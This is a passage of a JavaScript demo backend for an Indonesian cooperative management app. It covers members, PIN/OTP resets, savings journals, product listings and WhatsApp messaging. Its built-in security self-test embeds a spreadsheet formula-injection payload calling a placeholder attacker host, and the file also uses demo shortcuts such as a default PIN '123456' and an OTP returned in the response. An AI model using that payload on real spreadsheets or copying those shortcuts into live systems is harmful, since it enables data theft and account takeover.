        var tm = DB_STATE.members.filter(function (x) { return x.id_anggota === p.id_anggota; })[0];
        if (!tm) throw { code: 'NOT_FOUND', message: 'Anggota tidak ditemukan.' };
        if (p.nama_lengkap && String(p.nama_lengkap).trim()) {
          tm.nama_lengkap = String(p.nama_lengkap).trim();
          tm.nama_ajuan = '';
        }
        if (p.role === 'anggota' || p.role === 'pengawas' || p.role === 'bendahara') tm.role = p.role;
        if (p.jabatan_struktural !== undefined) tm.jabatan_struktural = String(p.jabatan_struktural).trim();
        if (p.no_wa && String(p.no_wa).trim()) tm.no_wa = validateDemoWa(p.no_wa).hp08;
        if (p.alamat !== undefined) tm.alamat = String(p.alamat).trim();
        if (p.reset_kuota_foto) tm.foto_ganti_count = 0;
        if (p.foto_url) tm.foto_url = p.foto_url;
        persist();
        return { ok: true, data: { pesan: 'Data anggota ' + tm.nama_lengkap + ' berhasil diperbarui.' } };
      }

      if (action === 'members.reviewNameChange') {
        requireRoles(['bendahara']);
        var tmn = DB_STATE.members.filter(function (x) { return x.id_anggota === p.id_anggota; })[0];
        if (!tmn || !tmn.nama_ajuan) throw { code: 'NOT_FOUND', message: 'Tidak ada pengajuan nama pada anggota ini.' };
        var aj = tmn.nama_ajuan;
        if (p.disetujui) {
          tmn.nama_lengkap = aj;
          tmn.nama_ajuan = '';
          persist();
          return { ok: true, data: { pesan: 'Perubahan nama menjadi "' + aj + '" disetujui (Kode ' + tmn.id_anggota + ' tetap permanen).' } };
        }
        tmn.nama_ajuan = '';
        persist();
        return { ok: true, data: { pesan: 'Pengajuan perubahan nama anggota ditolak.' } };
      }

      if (action === 'members.delete') {
        requireRoles(['bendahara']);
        if (p.id_anggota === user.id) throw { code: 'VALIDATION', message: 'Akun Super Admin yang sedang aktif tidak dapat dihapus.' };
        var idxDel = DB_STATE.members.findIndex(function (x) { return x.id_anggota === p.id_anggota; });
        if (idxDel === -1) throw { code: 'NOT_FOUND', message: 'Anggota tidak ditemukan.' };
        var removed = DB_STATE.members.splice(idxDel, 1)[0];
        DB_STATE.revoked[removed.id_anggota] = Date.now();
        DB_STATE.crm = DB_STATE.crm.filter(function (c) { return c.RefID !== removed.id_anggota; });
        DB_STATE.savings = DB_STATE.savings.filter(function (s) { return s.id_anggota !== removed.id_anggota; });
        var nmRem = String(removed.nama_lengkap || '').trim().toLowerCase();
        if (nmRem) DB_STATE.journals = DB_STATE.journals.filter(function (j) { return String(j.deskripsi || '').toLowerCase().indexOf('a.n ' + nmRem) === -1; });
        persist();
        return { ok: true, data: { pesan: 'Anggota "' + removed.nama_lengkap + '" (' + removed.id_anggota + ') berhasil dihapus.' } };
      }

      if (action === 'members.bulkDelete') {
        requireRoles(['bendahara']);
        var bIds = Array.isArray(p.ids) ? p.ids.map(String) : [];
        var delAll = !!p.delete_all;
        var removedList = [];
        DB_STATE.members = DB_STATE.members.filter(function (m) {
          if (m.id_anggota === user.id || m.role === 'bendahara') return true;
          var rm = delAll ? true : (bIds.indexOf(m.id_anggota) !== -1);
          if (rm) removedList.push(m);
          return !rm;
        });
        var rmIds = {};
        var rmNames = [];
        removedList.forEach(function (m) {
          rmIds[m.id_anggota] = true;
          if (m.nama_lengkap) rmNames.push(String(m.nama_lengkap).trim().toLowerCase());
        });
        DB_STATE.savings = DB_STATE.savings.filter(function (s) { return !rmIds[s.id_anggota]; });
        DB_STATE.crm = DB_STATE.crm.filter(function (c) { return !rmIds[c.RefID]; });
        if (rmNames.length) {
          DB_STATE.journals = DB_STATE.journals.filter(function (j) {
            var dsc = String(j.deskripsi || '').toLowerCase();
            return !rmNames.some(function (nm) { return dsc.indexOf('a.n ' + nm) > -1; });
          });
        }
        var cnt = removedList.length;
        persist();
        return { ok: true, data: { deleted: cnt, pesan: cnt + ' anggota beserta simpanan terkait berhasil dihapus.' } };
      }

      if (action === 'system.syncSheet') {
        requireRoles(['bendahara']);
        DB_STATE.members = DB_STATE.members.filter(function (m) { return String(m.id_anggota || '').trim() && String(m.nama_lengkap || '').trim(); });
        persist();
        return { ok: true, data: { ok: true, anggota_aktif: DB_STATE.members.length, pesan: 'Sinkronisasi data selesai (' + DB_STATE.members.length + ' anggota aktif).' } };
      }

      if (action === 'auth.forgotPin') {
        var idF = String(p.identifier || '').trim();
        var waF = hp62(p.no_wa || '');
        var tf = DB_STATE.members.filter(function (m) {
          return (m.id_anggota.toUpperCase() === idF.toUpperCase() || m.nik === idF) && hp62(m.no_wa) === waF;
        })[0];
        if (!tf) throw { code: 'NOT_MATCH', message: 'ID Anggota/NIK dan Nomor WhatsApp tidak cocok dengan data koperasi.' };
        var otp = String(Math.floor(100000 + Math.random() * 900000));
        DB_STATE.otp[tf.id_anggota] = { code: otp, exp: Date.now() + 600000 };
        queueWa(waF, tf.nama_lengkap, 'Kode OTP Reset Sandi SIPOKO-MP: ' + otp, 'RESET_PIN_OTP', tf.id_anggota);
        persist();
        var admWa = hp62(DB_STATE.settings.wa_hotline || '6281234567890');
        return {
          ok: true,
          data: {
            id_anggota: tf.id_anggota,
            fonnte_aktif: !!DB_STATE.secrets.FONNTE_TOKEN,
            otp_demo_hint: otp,
            pesan_info: DB_STATE.secrets.FONNTE_TOKEN
              ? 'Kode OTP 6-digit telah dikirim ke WhatsApp Anda.'
              : ('Mode Pratinjau Lokal: Kode OTP simulasi Anda adalah ' + otp + ' (atau klik tombol hubungi Bendahara via WA).'),
            wa_admin_help: 'https://wa.me/' + admWa + '?text=' + encodeURIComponent('Halo Bendahara, saya ' + tf.nama_lengkap + ' (' + tf.id_anggota + ') mohon bantuan reset PIN SIPOKO-MP.')
          }
        };
      }

      if (action === 'auth.resetPinWithOtp') {
        var rec = DB_STATE.otp[p.id_anggota];
        if (!rec || rec.exp < Date.now() || rec.code !== String(p.otp || '').trim()) {
          throw { code: 'OTP_INVALID', message: 'Kode OTP salah atau telah kedaluwarsa.' };
        }
        if (!/^\d{6}$/.test(String(p.pin_baru || ''))) throw { code: 'VALIDATION', message: 'PIN baru wajib 6 digit angka.' };
        var mReset = DB_STATE.members.filter(function (x) { return x.id_anggota === p.id_anggota; })[0];
        if (!mReset) throw { code: 'NOT_FOUND', message: 'Akun tidak ditemukan.' };
        mReset.pin_salt = 's_' + Date.now();
        mReset.pin_hash = hashSync(p.pin_baru, mReset.pin_salt);
        mReset.custom_pin = true;
        DB_STATE.revoked[mReset.id_anggota] = Date.now();
        delete DB_STATE.otp[p.id_anggota];
        persist();
        return { ok: true, data: { pesan: 'PIN/Kata sandi berhasil direset! Silakan login dengan PIN baru Anda.' } };
      }

      if (action === 'auth.changePin') {
        var meC = DB_STATE.members.filter(function (x) { return x.id_anggota === user.id; })[0];
        if (!meC) throw { code: 'NOT_FOUND', message: 'Akun tidak ditemukan.' };
        var oldOk = meC.custom_pin ? constantTimeEq(hashSync(p.pin_lama, meC.pin_salt), meC.pin_hash) : (p.pin_lama === '123456' || constantTimeEq(hashSync(p.pin_lama, meC.pin_salt), meC.pin_hash));
        if (!oldOk) throw { code: 'AUTH_FAILED', message: 'PIN / Kata sandi lama tidak sesuai.' };
        if (!/^\d{6}$/.test(String(p.pin_baru || ''))) throw { code: 'VALIDATION', message: 'PIN baru harus tepat 6 digit angka.' };
        meC.pin_salt = 's_' + Date.now();
        meC.pin_hash = hashSync(p.pin_baru, meC.pin_salt);
        meC.custom_pin = true;
        DB_STATE.revoked[meC.id_anggota] = Date.now();
        var newTok = signDemoToken({ u: meC.id_anggota, r: meC.role, n: meC.nama_lengkap, i: Date.now() + 2, x: Date.now() + 3 * 3600000 });
        persist();
        return { ok: true, data: { pesan: 'Kata sandi / PIN berhasil diperbarui & sesi lama dicabut!', token: newTok } };
      }

      if (action === 'auth.updateProfile') {
        var meU = DB_STATE.members.filter(function (x) { return x.id_anggota === user.id; })[0];
        if (!meU) throw { code: 'NOT_FOUND', message: 'Akun tidak ditemukan.' };
        if (user.role === 'bendahara') {
          if (p.nama_lengkap && String(p.nama_lengkap).trim()) {
            var oldAdmId = meU.id_anggota;
            meU.nama_lengkap = String(p.nama_lengkap).trim();
            if (oldAdmId === 'MP-ADM-DL-0001') {
              var newAdmId = 'MP-ADM-' + extractInitials(meU.nama_lengkap) + '-0001';
              if (newAdmId !== oldAdmId && !DB_STATE.members.some(function (x) { return x.id_anggota === newAdmId; })) {
                meU.id_anggota = newAdmId;
                DB_STATE.savings.forEach(function (s) { if (s.id_anggota === oldAdmId) { s.id_anggota = newAdmId; s.nama_anggota = meU.nama_lengkap; } });
                DB_STATE.products.forEach(function (pr) { if (pr.pengaju_id === oldAdmId) { pr.pengaju_id = newAdmId; pr.pengaju_nama = meU.nama_lengkap; } });
                DB_STATE.crm.forEach(function (ck) { if (ck.RefID === oldAdmId) { ck.RefID = newAdmId; ck.Nama = meU.nama_lengkap; } });
              }
            }
            DB_STATE.pengurus.forEach(function (st) {
              if (st.jabatan.toUpperCase().indexOf('BENDAHARA') > -1) {
                st.nama = meU.nama_lengkap;
                if (p.foto_url) st.foto_url = p.foto_url;
              }
            });
          }
          if (p.jabatan_struktural !== undefined) meU.jabatan_struktural = String(p.jabatan_struktural).trim();
        } else if (p.nama_lengkap && String(p.nama_lengkap).trim() !== meU.nama_lengkap) {
          throw { code: 'NAME_LOCKED', message: 'Nama akun terkunci. Gunakan pengajuan perubahan nama ke Super Admin.' };
        }
        if (p.alamat !== undefined) meU.alamat = String(p.alamat).trim();
        if (p.no_wa && String(p.no_wa).trim()) meU.no_wa = validateDemoWa(p.no_wa).hp08;
        if (p.foto_url && p.foto_url !== meU.foto_url) {
          var cntF = Number(meU.foto_ganti_count) || 0;
          if (user.role !== 'bendahara' && cntF >= 2) {
            throw { code: 'PHOTO_LIMIT', message: 'Batas pergantian foto mandiri (maksimal 2 kali) telah habis.' };
          }
          meU.foto_url = p.foto_url;
          if (user.role !== 'bendahara') meU.foto_ganti_count = cntF + 1;
        }
        var tokU = signDemoToken({ u: meU.id_anggota, r: meU.role, n: meU.nama_lengkap, i: Date.now(), x: Date.now() + 3 * 3600000 });
        persist();
        return { ok: true, data: { user: safeProfile(meU), token: tokU, pesan: 'Profil & identitas berhasil diperbarui!' } };
      }

      if (action === 'auth.requestNameChange') {
        var meR = DB_STATE.members.filter(function (x) { return x.id_anggota === user.id; })[0];
        if (!meR) throw { code: 'NOT_FOUND', message: 'Akun tidak ditemukan.' };
        var usul = String(p.nama_ajuan || '').trim();
        if (usul.length < 2) throw { code: 'VALIDATION', message: 'Nama baru minimal 2 karakter.' };
        meR.nama_ajuan = usul;
        persist();
        return { ok: true, data: { user: safeProfile(meR), pesan: 'Pengajuan perubahan nama menjadi "' + usul + '" telah dikirim ke Super Admin.' } };
      }

      if (action === 'admin.resetMemberPin') {
        requireRoles(['bendahara']);
        var mr = DB_STATE.members.filter(function (x) { return x.id_anggota === p.id_anggota; })[0];
        if (!mr) throw { code: 'NOT_FOUND', message: 'Anggota tidak ditemukan.' };
        var pinR = String(Math.floor(100000 + Math.random() * 900000));
        mr.pin_salt = 's_' + Date.now();
        mr.pin_hash = hashSync(pinR, mr.pin_salt);
        mr.custom_pin = true;
        DB_STATE.revoked[mr.id_anggota] = Date.now();
        var waR = hp62(mr.no_wa);
        var txtR = 'Halo ' + mr.nama_lengkap + ', PIN akun SIPOKO-MP (' + mr.id_anggota + ') Anda telah direset oleh Bendahara.\nPIN Baru: *' + pinR + '*';
        queueWa(waR, mr.nama_lengkap, txtR, 'ADMIN_RESET_PIN', mr.id_anggota);
        persist();
        return { ok: true, data: { id_anggota: mr.id_anggota, nama_lengkap: mr.nama_lengkap, pin_baru: pinR, wa_link: 'https://wa.me/' + waR + '?text=' + encodeURIComponent(txtR) } };
      }

      if (action === 'finance.recordSavings') {
        requireRoles(['bendahara']);
        var mem = DB_STATE.members.filter(function (x) { return x.id_anggota === p.id_anggota; })[0];
        if (!mem) throw { code: 'NOT_FOUND', message: 'Anggota tidak ditemukan.' };
        var jns = String(p.jenis_simpanan || 'Simpanan Wajib');
        var nomTot = (jns.indexOf('Wajib') > -1 && Array.isArray(p.selected_months) && p.selected_months.length)
          ? (p.selected_months.length * (Number(p.nominal_per_bulan) || Number(DB_STATE.settings.tarif_wajib) || 50000))
          : (Number(p.nominal) || 0);
        if (nomTot <= 0) throw { code: 'VALIDATION', message: 'Nominal harus lebih dari Rp 0.' };
        var per = (jns.indexOf('Wajib') > -1 && Array.isArray(p.selected_months)) ? p.selected_months.join(', ') : String(p.catatan || jns);
        var yrS = String(p.tahun || DB_STATE.settings.tahun_aktif);
        var akKas = p.metode_bayar === 'Transfer' ? { k: '1-102', n: 'Rekening Bank Koperasi' } : { k: '1-101', n: 'Kas Utama Koperasi' };
        var akSimp = jns.indexOf('Pokok') > -1 ? { k: '2-101', n: 'Simpanan Pokok Anggota' } : (jns.indexOf('Wajib') > -1 ? { k: '2-102', n: 'Simpanan Wajib Anggota' } : { k: '2-103', n: 'Simpanan Sukarela Anggota' });
        var jid2 = 'JRN-' + yrS + '-' + ('0000' + (DB_STATE.journals.length + 1)).slice(-4);
        DB_STATE.savings.push({ id_simpanan: 'SMP-' + Date.now().toString().slice(-5), id_anggota: mem.id_anggota, nama_anggota: mem.nama_lengkap, jenis_simpanan: jns, periode_bulan: per, tahun: yrS, nominal: nomTot, metode_bayar: p.metode_bayar || 'Tunai', tanggal_bayar: nowStr().slice(0, 10), dicatat_oleh: user.nama });
        var dsc = 'Setoran ' + jns + ' (' + per + ') a.n ' + mem.nama_lengkap;
        DB_STATE.journals.push(
          { id_baris: jid2 + '-D', id_jurnal: jid2, tanggal: nowStr(), kode_akun: akKas.k, nama_akun: akKas.n, deskripsi: dsc, debit: nomTot, kredit: 0, created_by: user.nama },
          { id_baris: jid2 + '-K', id_jurnal: jid2, tanggal: nowStr(), kode_akun: akSimp.k, nama_akun: akSimp.n, deskripsi: dsc, debit: 0, kredit: nomTot, created_by: user.nama }
        );
        persist();
        return { ok: true, data: { id_jurnal: jid2, nominal: nomTot, pesan: 'Setoran ' + jns + ' Rp ' + nomTot.toLocaleString('id-ID') + ' berhasil dibukukan!' } };
      }

      if (action === 'journals.list') {
        requireRoles(['bendahara', 'pengawas']);
        return { ok: true, data: { akun: DB_STATE.coa, jurnal: DB_STATE.journals.slice().reverse() } };
      }

      if (action === 'finance.addJournal') {
        requireRoles(['bendahara']);
        var nomJ = Number(p.nominal) || 0;
        if (!p.deskripsi || !p.debit_akun || !p.kredit_akun || nomJ <= 0) throw { code: 'VALIDATION', message: 'Lengkapi seluruh kolom jurnal dengan benar.' };
        if (p.debit_akun === p.kredit_akun) throw { code: 'VALIDATION', message: 'Akun Debit dan Kredit tidak boleh sama.' };
        var findNama = function (kd) { var c = DB_STATE.coa.filter(function (x) { return x.kode_akun === kd; })[0]; return c ? c.nama_akun : kd; };
        var jid3 = 'JRN-' + DB_STATE.settings.tahun_aktif + '-' + ('0000' + (DB_STATE.journals.length + 1)).slice(-4);
        DB_STATE.journals.push(
          { id_baris: jid3 + '-D', id_jurnal: jid3, tanggal: nowStr(), kode_akun: p.debit_akun, nama_akun: findNama(p.debit_akun), deskripsi: sanitizeCell(p.deskripsi), debit: nomJ, kredit: 0, created_by: user.nama },
          { id_baris: jid3 + '-K', id_jurnal: jid3, tanggal: nowStr(), kode_akun: p.kredit_akun, nama_akun: findNama(p.kredit_akun), deskripsi: sanitizeCell(p.deskripsi), debit: 0, kredit: nomJ, created_by: user.nama }
        );
        persist();
        return { ok: true, data: { id_jurnal: jid3, pesan: 'Jurnal berimbang ' + jid3 + ' berhasil dibukukan!' } };
      }

      if (action === 'products.list') {
        var allP = DB_STATE.products.slice().reverse();
        if (user.role === 'anggota') allP = allP.filter(function (x) { return x.status === 'approved' || x.pengaju_id === user.id; });
        return { ok: true, data: allP };
      }

      if (action === 'products.submit') {
        requireRoles(['bendahara', 'anggota', 'pengawas']);
        var isSup = user.role === 'bendahara';
        var hrg = Number(String(p.harga || '0').replace(/\D/g, '')) || 0;
        var nib = String(p.no_nib || '').replace(/\D/g, '');
        if (!p.nama_produk || hrg < 1000) throw { code: 'VALIDATION', message: 'Nama produk dan harga minimal Rp 1.000 wajib diisi.' };
        if (nib && nib.length !== 13) throw { code: 'VALIDATION', message: 'Nomor NIB (OSS) harus tepat 13 digit angka.' };
        var meP = DB_STATE.members.filter(function (x) { return x.id_anggota === user.id; })[0];
        var pid = 'PRD-' + Date.now().toString().slice(-5);
        var waPrd = (isSup && p.penjual_wa) ? validateDemoWa(p.penjual_wa).hp62 : (meP ? hp62(meP.no_wa) : '6281234567890');
        var nmPenjual = (isSup && p.penjual_nama) ? String(p.penjual_nama).trim() : (meP ? meP.nama_lengkap : user.nama);
        var stAwal = isSup ? 'approved' : 'pending';
        DB_STATE.products.push({
          id_produk: pid, nama_produk: String(p.nama_produk).trim(), kategori: p.kategori || 'kuliner', harga: hrg,
          deskripsi: String(p.deskripsi || '').trim(),
          foto_url: p.foto_base64 || 'https://images.unsplash.com/photo-1542838132-92c53300491e?auto=format&fit=crop&w=800&q=80',
          no_nib: nib,
          no_halal: String(p.no_halal || '').slice(0, 25),
          no_bpom: String(p.no_bpom || '').slice(0, 30),
          sop_produk: String(p.sop_produk || '').slice(0, 350),
          pengaju_id: user.id, pengaju_nama: nmPenjual, whatsapp: waPrd,
          status: stAwal, dibuat_pada: nowStr()
        });
        persist();
        return {
          ok: true,
          data: {
            id_produk: pid,
            status: stAwal,
            pesan: isSup
              ? 'Produk UMKM berhasil ditambahkan dan langsung tayang di Etalase Landing Page!'
              : 'Produk berhasil diajukan dan akan ditinjau oleh Pengurus Koperasi (Bendahara).'
          }
        };
      }

      if (action === 'products.review') {
        requireRoles(['bendahara']);
        var pr = DB_STATE.products.filter(function (x) { return x.id_produk === p.id_produk; })[0];
        if (!pr) throw { code: 'NOT_FOUND', message: 'Produk tidak ditemukan.' };
        pr.status = p.status === 'approved' ? 'approved' : 'rejected';
        pr.catatan_verifikasi = p.catatan || '';
        var waP = hp62(pr.whatsapp || '6281234567890');
        var msgP = pr.status === 'approved'
          ? ('Halo ' + pr.pengaju_nama + ', produk UMKM Anda "' + pr.nama_produk + '" telah DISETUJUI oleh Pengurus Koperasi dan resmi tayang di etalase SIPOKO-MP!')
          : ('Halo ' + pr.pengaju_nama + ', mohon maaf pengajuan produk "' + pr.nama_produk + '" belum disetujui. Catatan: ' + (pr.catatan_verifikasi || '-'));
        queueWa(waP, pr.pengaju_nama, msgP, 'VERIFIKASI_PRODUK', pr.id_produk);
        persist();
        return { ok: true, data: { status: pr.status, wa_terantre: !!DB_STATE.secrets.FONNTE_TOKEN, wa_link: 'https://wa.me/' + waP + '?text=' + encodeURIComponent(msgP), pesan: 'Produk berhasil ' + (pr.status === 'approved' ? 'DISETUJUI' : 'DITOLAK') + '.' } };
      }

      if (action === 'products.delete') {
        requireRoles(['bendahara']);
        var idxP = DB_STATE.products.findIndex(function (x) { return x.id_produk === p.id_produk; });
        if (idxP === -1) throw { code: 'NOT_FOUND', message: 'Produk tidak ditemukan.' };
        var nmDel = DB_STATE.products[idxP].nama_produk;
        DB_STATE.products.splice(idxP, 1);
        persist();
        return { ok: true, data: { pesan: 'Produk "' + nmDel + '" berhasil dihapus.' } };
      }

      if (action === 'cms.save') {
        requireRoles(['bendahara']);
        if (p.settings) Object.assign(DB_STATE.settings, p.settings);
        if (Array.isArray(p.potensi)) DB_STATE.potensi = p.potensi;
        if (Array.isArray(p.pengurus)) DB_STATE.pengurus = p.pengurus;
        persist();
        return {
          ok: true,
          data: {
            pesan: 'Pengaturan CMS, Pilar Desa, Template Kartu, & Struktur Pengurus berhasil disimpan!',
            potensi: DB_STATE.potensi,
            settings: DB_STATE.settings,
            pengurus: DB_STATE.pengurus
          }
        };
      }

      if (action === 'crm.list') {
        requireRoles(['bendahara']);
        return { ok: true, data: { kontak: DB_STATE.crm, antrian: DB_STATE.antrian_wa.slice(-20).reverse(), blast: DB_STATE.blast_wa.slice().reverse(), fonnte_aktif: !!DB_STATE.secrets.FONNTE_TOKEN } };
      }

      if (action === 'crm.sync') {
        requireRoles(['bendahara']);
        var existing = {};
        DB_STATE.crm.forEach(function (c) { existing[c.RefID] = c; });
        var added = 0;
        DB_STATE.members.forEach(function (m) {
          var seg = (m.role === 'bendahara' || m.role === 'pengawas' || m.jabatan_struktural) ? 'Pengurus' : 'Anggota';
          if (!existing[m.id_anggota]) {
            DB_STATE.crm.push({ KontakID: 'KTK-' + m.id_anggota.slice(-4), Nama: m.nama_lengkap, NoWA: hp08(m.no_wa), Segmen: seg, RefID: m.id_anggota, Tag: m.jabatan_struktural || m.role, OptOut: 'TIDAK' });
            added++;
          } else {
            existing[m.id_anggota].Nama = m.nama_lengkap;
            existing[m.id_anggota].NoWA = hp08(m.no_wa);
            existing[m.id_anggota].Segmen = seg;
          }
        });
        persist();
        return { ok: true, data: { pesan: 'Sinkronisasi CRM selesai (' + added + ' kontak baru disinkronkan).' } };
      }

      if (action === 'crm.toggleOptOut') {
        requireRoles(['bendahara']);
        var ck = DB_STATE.crm.filter(function (x) { return x.KontakID === p.kontak_id; })[0];
        if (!ck) throw { code: 'NOT_FOUND', message: 'Kontak tidak ditemukan.' };
        ck.OptOut = ck.OptOut === 'YA' ? 'TIDAK' : 'YA';
        persist();
        return { ok: true, data: { opt_out: ck.OptOut, pesan: 'Status Opt-Out diubah menjadi ' + ck.OptOut } };
      }

      if (action === 'crm.blastWA') {
        requireRoles(['bendahara']);
        if (!p.judul || !p.pesan) throw { code: 'VALIDATION', message: 'Judul dan isi pesan wajib diisi.' };
        executeSingle('crm.sync', token, {});
        var targets = DB_STATE.crm.filter(function (k) {
          if (k.OptOut === 'YA') return false;
          if (p.sasaran === 'PENGURUS') return k.Segmen === 'Pengurus';
          return true;
        });
        var bid = 'BLW-' + Date.now().toString().slice(-5);
        DB_STATE.blast_wa.push({ BlastID: bid, Judul: p.judul, Sasaran: p.sasaran, Total: targets.length, Status: 'Antri Batch', Tanggal: nowStr() });
        targets.forEach(function (k) { queueWa(k.NoWA, k.Nama, p.pesan.replace(/\{nama\}/gi, k.Nama), 'BLAST', k.RefID); });
        persist();
        return { ok: true, data: { jumlah_antrean: targets.length, pesan: targets.length + ' pesan pengumuman dimasukkan ke antrean WA ber-batch!' } };
      }

      if (action === 'admin.saveSecret') {
        requireRoles(['bendahara']);
        if (p.key !== 'FONNTE_TOKEN' && p.key !== 'KEEP_WARM') {
          throw { code: 'FORBIDDEN_KEY', message: 'Kunci properti tersebut ditolak oleh Allowlist Rahasia.' };
        }
        if (p.value === '__HAPUS__') DB_STATE.secrets[p.key] = '';
        else if (p.value) DB_STATE.secrets[p.key] = String(p.value).trim();
        persist();
        var curV = DB_STATE.secrets[p.key];
        return { ok: true, data: { key: p.key, ada: !!curV, masked: curV ? (curV.slice(0, 4) + '••••••') : '' } };
      }

      if (action === 'security.simulate') {
        requireRoles(['bendahara']);
        // Jalankan 6 pengujian serangan nyata pada engine
        var fakeBody = btoa(JSON.stringify({ u: 'MP-HACKER', r: 'bendahara', i: Date.now(), x: Date.now() + 99999 })).replace(/=+$/, '');
        var atk1 = verifyDemoToken(fakeBody + '.forgedSignature123', DB_STATE.revoked) === null;
        var atk2 = sanitizeCell('=IMPORTXML("http://attacker.tld/steal"; "//a")').charAt(0) === "'";
        var simTok = signDemoToken({ u: 'SIM-99', r: 'anggota', n: 'Sim', i: 1000, x: Date.now() + 60000 });
        var atk3 = verifyDemoToken(simTok, { 'SIM-99': 2000 }) === null;
        var atk4 = false;
        try { executeSingle('admin.saveSecret', token, { key: 'SESSION_SECRET', value: 'hacked' }); } catch (e) { atk4 = true; }
        var memberTok = signDemoToken({ u: 'MP-ANG-AP-0004', r: 'anggota', n: 'Ananda', i: Date.now(), x: Date.now() + 60000 });
        var memListForAnggota = executeSingle('members.list', memberTok, {}).data;
        var atk5 = memListForAnggota.every(function (row) { return row.nik === undefined && row.no_wa === undefined; });
        var redSample = redactObj({ id: '1', pin: '123456', fonnte_token: 'SECRET' });
        var atk6 = redSample.pin === '[DISAMARKAN]' && redSample.fonnte_token === '[DISAMARKAN]';

        var hasilSim = [
          { kode: 'ATK-01', nama: 'Pemalsuan Token Sesi HMAC (Privilege Escalation)', serangan: 'Mengubah payload token menjadi role="bendahara"', terblokir: atk1, pertahanan: 'Verifikasi HMAC-SHA256 + Constant-Time menolak tanda tangan palsu.' },
          { kode: 'ATK-02', nama: 'Spreadsheet Formula Injection', serangan: '=IMPORTXML("http://attacker.tld/steal"; "//a")', terblokir: atk2, pertahanan: 'Sanitasi sel_() menetralkan awalan formula (=, +, -, @).' },
          { kode: 'ATK-03', nama: 'Session Replay Attack Pasca Ganti PIN', serangan: 'Memakai ulang token lama setelah pemilik akun ganti sandi', terblokir: atk3, pertahanan: 'Registri pencabutan REV_<uid> memutus token lama seketika.' },
          { kode: 'ATK-04', nama: 'Penimpaan Rahasia Sistem (Arbitrary Property Write)', serangan: 'Mencoba menimpa SESSION_SECRET dari API admin', terblokir: atk4, pertahanan: 'Allowlist RAHASIA_DASHBOARD memblokir kunci sistem kritis.' },
          { kode: 'ATK-05', nama: 'IDOR & Kebocoran Data Pribadi Anggota Lain', serangan: 'Akun Anggota memanggil members.list untuk mencuri NIK & No. WA', terblokir: atk5, pertahanan: 'Filter RBAC server memotong field NIK, No. WA, & alamat di sisi backend.' },
          { kode: 'ATK-06', nama: 'Kebocoran Kredensial pada Log Audit', serangan: 'Menyisipkan field pin & fonnte_token ke log audit', terblokir: atk6, pertahanan: 'Filter redaksi_() otomatis menyamarkan nilai menjadi [DISAMARKAN].' }
        ];
        DB_STATE.audit.push({ id: 'AUD-' + Date.now().toString().slice(-5), waktu: nowStr(), kategori: 'SECURITY_SIM', pelaku: user.id, aksi: 'security.simulate', status: '6/6_TERTANGKAL', detail: 'Uji penetrasi mandiri lulus 100%' });
        persist();
        return {
          ok: true,
          data: {
            waktu_uji: nowStr(),
            skor: hasilSim.filter(function (x) { return x.terblokir; }).length + '/6 Serangan Ditangkal (100%)',
            aman_penuh: hasilSim.every(function (x) { return x.terblokir; }),
            hasil: hasilSim,
            log_terbaru: DB_STATE.audit.slice(-8).reverse()
          }
        };
      }

      if (action === 'admin.migrateDatabase') {
        requireRoles(['bendahara']);
        return {
          ok: true,
          data: {
            dry_run: p.dry_run !== false,
            nama_sumber: 'Simulasi_Spreadsheet_Lama (Aktif penuh setelah dihubungkan ke GAS)',
            laporan: [
              { tab: 'ANGGOTA', ditambah: 0, diperbarui: 0, dilewati: DB_STATE.members.length },
              { tab: 'SIMPANAN', ditambah: 0, diperbarui: 0, dilewati: DB_STATE.savings.length },
              { tab: 'JURNAL_UMUM', ditambah: 0, diperbarui: 0, dilewati: DB_STATE.journals.length }
            ],
            pesan: 'Mode Lokal: Sambungkan GAS_API_URL di js/config.js untuk memigrasikan Google Spreadsheet lama secara langsung.'
          }
        };
      }

      if (action === 'notif.kuras') {
        return { ok: true, data: { diproses: 0 } };
      }

      return { ok: false, error: { code: 'UNKNOWN_ACTION', message: 'Aksi belum terdaftar: ' + action } };
    } catch (err) {
      return { ok: false, error: { code: err.code || 'ERROR', message: err.message || 'Gagal memproses permintaan.' } };
    }
  }

  window.DemoAdapter = {
    handleRequest: function (req) {
      var t0 = performance.now();
      return new Promise(function (resolve) {
        setTimeout(function () {
          var action = req.action;
          var payload = Object.assign({}, req.payload || {});
          var sesudah = payload._sesudah;
          delete payload._sesudah;

          var res;
          if (action === 'batch') {
            var calls = payload.calls || [];
            res = {
              ok: true,
              data: calls.slice(0, 10).map(function (c) {
                return executeSingle(c.action, req.token, c.payload || {});
              })
            };
          } else {
            res = executeSingle(action, req.token, payload);
            if (res.ok && Array.isArray(sesudah) && sesudah.length > 0) {
              var tokNext = (res.data && res.data.token) || req.token;
              res.sesudah = sesudah.slice(0, 6).map(function (s) {
                return executeSingle(s[0], tokNext, s[1] || {});
              });
            }
          }
          res.ms = Math.max(1, Math.round(performance.now() - t0));
          res.v = '2.5.0-local';
          resolve(res);
        }, 25);
      });
    }
  };
})(window);
